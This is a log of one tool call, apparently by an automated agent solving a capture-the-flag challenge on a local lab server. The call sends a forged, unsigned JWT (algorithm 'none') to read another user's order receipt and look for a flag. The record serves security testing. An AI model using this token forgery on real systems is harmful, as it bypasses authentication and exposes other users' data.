# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回200且含flag则任务完成；若302则需尝试其他user_id或放弃JWT伪造路径","directly_call_identifier":"jwt_alg_none_cross_user_receipt","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxMDAzMX0.","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32844/order/300123/receipt"},"next_movements":[{"id":"jwt_alg_none_proper_forge","op":"doing"}]}
```

